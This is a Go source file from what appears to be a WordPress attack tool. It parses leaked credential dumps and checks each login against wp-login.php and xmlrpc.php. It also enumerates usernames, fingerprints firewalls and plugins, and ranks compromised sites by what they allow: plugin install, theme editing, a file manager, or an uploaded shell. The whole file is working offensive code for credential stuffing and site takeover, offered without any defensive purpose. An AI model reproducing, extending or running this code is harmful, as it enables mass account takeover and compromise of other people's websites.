package main

import (
	"context"
	"errors"
	"fmt"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"
)

var PluginPatterns = map[string][]string{
	"woocommerce":                {"woocommerce", "wc-admin", "wc-block"},
	"wp_file_manager":            {"wp-file-manager", "file-manager"},
	"elementor":                  {"elementor"},
	"wordpress_seo":              {"wordpress-seo", "wpseo"},
	"contact_form_7":             {"contact-form-7", "wpcf7"},
	"akismet":                    {"akismet"},
	"jetpack":                    {"jetpack"},
	"classic_editor":             {"classic-editor"},
	"w3_total_cache":             {"w3-total-cache"},
	"wp_super_cache":             {"wp-super-cache"},
	"really_simple_ssl":          {"really-simple-ssl"},
	"litespeed_cache":            {"litespeed-cache"},
	"all_in_one_seo":             {"all-in-one-seo-pack", "aioseo"},
	"duplicator":                 {"duplicator"},
	"backup_migration":           {"backup-backup", "backup-migration"},
	"updraftplus":                {"updraftplus"},
	"revslider":                  {"revslider"},
	"js_composer":                {"js_composer"},
	"layer_slider":               {"LayerSlider"},
	"gravity_forms":              {"gravityforms", "gravity-forms"},
	"ninja_forms":                {"ninja-forms"},
	"wpforms":                    {"wpforms"},
	"mailchimp":                  {"mailchimp-for-wp"},
	"header_footer_code":         {"header-footer-code"},
	"insert_headers_and_footers": {"insert-headers-and-footers"},
	"code_snippets":              {"code-snippets"},
	"filebird":                   {"filebird"},
	"enable_media_replace":       {"enable-media-replace"},
	"regenerate_thumbnails":      {"regenerate-thumbnails"},
	"woocommerce_pdf_invoices":   {"woocommerce-pdf-invoices"},
	"stripe_gateway":             {"woocommerce-gateway-stripe"},
	"paypal_gateway":             {"woocommerce-gateway-paypal"},
	"tatsu":                      {"tatsubuilder", "tatsu"},
	"wp_automatic":               {"wp-automatic", "wp automatic"},
	"breeze":                     {"breeze", "breeze-cache"},
	"ccx":                        {"ccx"},
	"contact_form_supsystic":     {"contact-form-by-supsystic", "supsystic"},
}

var (
	reGenerator    = regexp.MustCompile(`(?i)<meta[^>]+name=["']generator["'][^>]+content=["']([^"']*)["']`)
	reWPVersion    = regexp.MustCompile(`(?i)wordpress\s*([0-9.]+)`)
	reReadmeVer    = regexp.MustCompile(`(?i)(?:version|stable tag)[\s:]+([0-9.]+)`)
	reUserNameJSON = regexp.MustCompile(`"name":"(.*?)"`)
)

var reTagPrefix = regexp.MustCompile(`^\[[^\]]{1,12}\]\s*`)

// ParseTarget understands every dump format we have seen:
//
//	url#user@pass   url|user|pass   url:user:pass   "[IN] url:user:pass"
func ParseTarget(raw string) (loginURL, username, password string) {
	t := strings.TrimSpace(raw)
	if t == "" {
		return "", "", ""
	}
	t = reTagPrefix.ReplaceAllString(t, "")
	t = strings.TrimSpace(t)
	if strings.HasPrefix(t, "//") {
		t = "https:" + t
	}
	// url#user@pass / url#user:pass
	if i := strings.Index(t, "#"); i > 0 {
		head, tail := t[:i], t[i+1:]
		if u, p, ok := strings.Cut(tail, "@"); ok {
			return head, u, p
		}
		if u, p, ok := strings.Cut(tail, ":"); ok {
			return head, u, p
		}
		return head, tail, ""
	}
	// url|user|pass
	if i := strings.Index(t, "|"); i > 0 {
		parts := strings.Split(t, "|")
		if len(parts) >= 3 {
			return parts[0], parts[1], strings.Join(parts[2:], "|")
		}
		return parts[0], parts[1], ""
	}
	// url:user:pass — split on the last two colons (scheme colon is earlier)
	if strings.Count(t, ":") >= 2 {
		last := strings.LastIndex(t, ":")
		rest := t[:last]
		prev := strings.LastIndex(rest, ":")
		if prev > 0 {
			candidate := t[:prev]
			pw := t[last+1:]
			usr := t[prev+1 : last]
			if strings.Contains(candidate, ".") || strings.Contains(candidate, "/") {
				return candidate, usr, pw
			}
		}
	}
	return t, "", ""
}

func normalizeURL(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	if !strings.HasPrefix(raw, "http://") && !strings.HasPrefix(raw, "https://") {
		raw = "https://" + raw
	}
	u, err := url.Parse(raw)
	if err != nil || u.Host == "" {
		return raw
	}
	path := u.Path
	if strings.HasSuffix(path, ".php") || strings.Contains(raw, "wp-login.php") || strings.Contains(raw, "wp-admin") {
		return raw
	}
	return strings.TrimRight(raw, "/") + "/wp-login.php"
}

func baseURL(raw string) string {
	u, err := url.Parse(normalizeURL(raw))
	if err != nil || u.Host == "" {
		u, err = url.Parse(raw)
		if err != nil {
			return raw
		}
	}
	scheme := u.Scheme
	if scheme == "" {
		scheme = "https"
	}
	return scheme + "://" + u.Host
}

func join(base, path string) string {
	return strings.TrimRight(base, "/") + "/" + strings.TrimLeft(path, "/")
}

func detectWPVersion(html string) string {
	if m := reGenerator.FindStringSubmatch(html); m != nil {
		if v := reWPVersion.FindStringSubmatch(m[1]); v != nil {
			return v[1]
		}
	}
	low := strings.ToLower(html)
	for _, marker := range []string{"wp-content/themes", "wp-includes/css", "ver="} {
		if i := strings.Index(low, marker+"?ver="); i >= 0 {
			rest := low[i+len(marker)+5:]
			j := 0
			for j < len(rest) && (rest[j] >= '0' && rest[j] <= '9' || rest[j] == '.') {
				j++
			}
			if j > 2 {
				return rest[:j]
			}
		}
	}
	return ""
}

func detectWAF(resp *Response) string {
	if resp == nil {
		return ""
	}
	body := strings.ToLower(resp.Body)
	server := strings.ToLower(resp.HeaderGet("Server") + " " + resp.HeaderGet("X-Powered-By"))
	switch {
	case resp.Status == 403 && strings.Contains(body, "cloudflare"):
		return "Cloudflare"
	case strings.Contains(body, "attention required! | cloudflare") || strings.Contains(body, "cf-ray") == false && resp.HeaderGet("cf-ray") != "":
		return "Cloudflare"
	case resp.HeaderGet("cf-ray") != "":
		return "Cloudflare"
	case resp.HeaderGet("x-sucuri-id") != "":
		return "Sucuri"
	case resp.HeaderGet("x-cdn") == "Incapsula" || strings.Contains(body, "incap_ses"):
		return "Imperva"
	case strings.Contains(body, "mod_security") || strings.Contains(body, "not acceptable!"):
		return "ModSecurity"
	case resp.Status == 406:
		return "WAF (406)"
	case resp.Status == 403 && (strings.Contains(body, "access denied") || strings.Contains(body, "forbidden")):
		return "WAF 403 / IP ban"
	case strings.Contains(server, "wordfence"):
		return "Wordfence"
	}
	if strings.Contains(body, "wordfence") {
		return "Wordfence"
	}
	return ""
}

func DetectPlugins(html string) []string {
	low := strings.ToLower(html)
	out := []string{}
	seen := map[string]bool{}
	for key, pats := range PluginPatterns {
		for _, p := range pats {
			if strings.Contains(low, strings.ToLower(p)) {
				if !seen[key] {
					seen[key] = true
					out = append(out, key)
				}
				break
			}
		}
	}
	return out
}

func DetectCapabilities(html string) []string {
	low := strings.ToLower(html)
	caps := []string{}
	add := func(c string) {
		for _, x := range caps {
			if x == c {
				return
			}
		}
		caps = append(caps, c)
	}
	if strings.Contains(low, "woocommerce") || strings.Contains(low, "wc-admin") {
		add("woocommerce")
	}
	if strings.Contains(low, "wp-file-manager") || strings.Contains(low, "file-manager") {
		add("wp_file_manager")
	}
	if strings.Contains(low, "plugin-install.php") || strings.Contains(low, "install_plugins") || strings.Contains(low, "install-plugin") {
		add("plugin_install")
	}
	if strings.Contains(low, "theme-editor.php") || strings.Contains(low, "theme_editor") {
		add("theme_editor")
	}
	if strings.Contains(low, "post-new.php?post_type=page") {
		add("add_page")
	}
	if strings.Contains(low, "post-new.php") {
		add("add_post")
	}
	return caps
}

func classifyError(err error, status int) string {
	if err == nil {
		switch status {
		case 401, 403:
			return "forbidden"
		}
		return ""
	}
	msg := strings.ToLower(err.Error())
	switch {
	case errors.Is(err, context.DeadlineExceeded) || strings.Contains(msg, "timeout") || strings.Contains(msg, "deadline exceeded"):
		return "timeout"
	case strings.Contains(msg, "no such host"):
		return "dns"
	case strings.Contains(msg, "connection refused"):
		return "refused"
	case strings.Contains(msg, "reset by peer"):
		return "reset"
	case strings.Contains(msg, "certificate") || strings.Contains(msg, "tls"):
		return "tls"
	case strings.Contains(msg, "too many redirects"):
		return "redirect_loop"
	case errors.Is(err, context.Canceled):
		return "canceled"
	}
	return "unknown"
}

func pickPrimaryStatus(caps, plugins []string, cves []CVEHit, shell bool) string {
	if shell {
		return "shell_uploaded"
	}
	for _, c := range cves {
		if c.Status == "vulnerable" {
			return "cve_vulnerable"
		}
	}
	has := func(list []string, v string) bool {
		for _, x := range list {
			if x == v {
				return true
			}
		}
		return false
	}
	if has(caps, "woocommerce") || has(plugins, "woocommerce") {
		return "woocommerce"
	}
	if has(caps, "wp_file_manager") || has(plugins, "wp_file_manager") {
		return "wp_file_manager"
	}
	for _, c := range []string{"plugin_install", "theme_editor", "add_page", "add_post"} {
		if has(caps, c) {
			return c
		}
	}
	return "success"
}

// ---------- login / user enum / xmlrpc ----------

var (
	successMarkers = []string{"wp-admin/profile.php", "wp-admin/admin.php", "wp-admin/index.php", "id=\"wpadminbar\"", "name=\"admin_email\"", "wp-admin-bar-logout", "action=logout", "howdy"}
	failureMarkers = []string{"login_error", "incorrect password", "invalid username", "error: the password", "error: the username", "authentication failed"}
)

func WPLogin(ctx context.Context, s *Session, base, user, pass string, timeout time.Duration) bool {
	if _, err := s.PostForm(ctx, join(base, "/wp-login.php"), map[string]string{
		"log": user, "pwd": pass, "wp-submit": "Log In", "testcookie": "1",
		"redirect_to": join(base, "/wp-admin/"),
	}, nil, timeout); err != nil {
		return false
	}
	// Only /wp-admin/ decides. Plenty of installs bounce a failed login to
	// /wp-admin/ too, and a theme can contain the word "dashboard" in its login
	// page — both used to report logins that did not exist.
	return adminSession(ctx, s, base, timeout)
}

// adminSession is the strict test: with the cookies the login left behind,
// /wp-admin/ must answer 200, carry the admin chrome and not be the login form.
func adminSession(ctx context.Context, s *Session, base string, timeout time.Duration) bool {
	admin, err := s.Get(ctx, join(base, "/wp-admin/"), timeout)
	if err != nil || admin == nil {
		return false
	}
	b := strings.ToLower(admin.Body)
	if admin.Status != 200 {
		return false
	}
	if strings.Contains(b, `id="loginform"`) || strings.Contains(b, "user_login") && strings.Contains(b, "user_pass") {
		return false
	}
	for _, marker := range []string{
		"wpadminbar", "wp-admin-bar", "adminmenu", `id="wpwrap"`,
		"wp-admin/css", "dashboard", "howdy",
	} {
		if strings.Contains(b, marker) {
			return true
		}
	}
	return false
}

func XMLRPCAttack(ctx context.Context, s *Session, base, user, pass string, timeout time.Duration) bool {
	body := fmt.Sprintf(`<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>%s</value></param><param><value>%s</value></param></params></methodCall>`, user, pass)
	resp, err := s.PostXML(ctx, join(base, "/xmlrpc.php"), body, timeout)
	if err != nil {
		return false
	}
	return strings.Contains(resp.Body, "blogName") || strings.Contains(resp.Body, "isAdmin")
}

func enumerateUsers(ctx context.Context, s *Session, base string, timeout time.Duration) []string {
	users := []string{}
	if resp, err := s.Get(ctx, join(base, "/wp-json/wp/v2/users"), timeout); err == nil && resp.Status == 200 && strings.Contains(resp.Body, "slug") {
		for _, m := range reUserNameJSON.FindAllStringSubmatch(resp.Body, -1) {
			users = append(users, m[1])
		}
	}
	for i := 1; i <= 5; i++ {
		resp, err := s.Get(ctx, join(base, "/?author="+strconv.Itoa(i)), timeout)
		if err != nil || !strings.Contains(resp.URL, "/author/") {
			continue
		}
		name := strings.Split(strings.Split(resp.URL, "/author/")[1], "/")[0]
		dup := false
		for _, u := range users {
			if u == name {
				dup = true
			}
		}
		if !dup && name != "" {
			users = append(users, name)
		}
	}
	if len(users) == 0 {
		return []string{"admin"}
	}
	return users
}

// CredCandidate is one way a stored "url#user@pass" line could be split.
type CredCandidate struct {
	User string
	Pass string
}

// ParseTargetCandidates returns every plausible (user, password) split of a
// saved line. Saved creds are ambiguous: an email login contains '@', and a
// password may contain '@', '#' or ':' too, so a single split silently produces
// wrong passwords. The caller tries each until the site accepts one.
func ParseTargetCandidates(raw string) []CredCandidate {
	t := strings.TrimSpace(reTagPrefix.ReplaceAllString(raw, ""))
	if t == "" {
		return nil
	}
	var rest string
	switch {
	case strings.Contains(t, "#"):
		if i := strings.Index(t, "#"); i > 0 {
			rest = t[i+1:]
		}
	case strings.Count(t, "|") >= 2:
		parts := strings.SplitN(t, "|", 3)
		rest = parts[1] + "@" + parts[2]
	case strings.Count(t, ":") >= 2:
		// url:user:pass — drop scheme then take the rest
		if i := strings.Index(t, "://"); i > 0 {
			if j := strings.Index(t[i+3:], ":"); j >= 0 {
				rest = t[i+3+j+1:]
			}
		}
	}
	if rest == "" {
		return nil
	}

	out := []CredCandidate{}
	seen := map[string]bool{}
	add := func(u, p string) {
		if u == "" || seen[u+"\x00"+p] {
			return
		}
		seen[u+"\x00"+p] = true
		out = append(out, CredCandidate{User: u, Pass: p})
	}
	if i := strings.Index(rest, "@"); i > 0 {
		add(rest[:i], rest[i+1:])
	}
	if i := strings.LastIndex(rest, "@"); i > 0 {
		add(rest[:i], rest[i+1:])
	}
	if i := strings.Index(rest, ":"); i > 0 {
		add(rest[:i], rest[i+1:])
	}
	if i := strings.LastIndex(rest, ":"); i > 0 {
		add(rest[:i], rest[i+1:])
	}
	return out
}
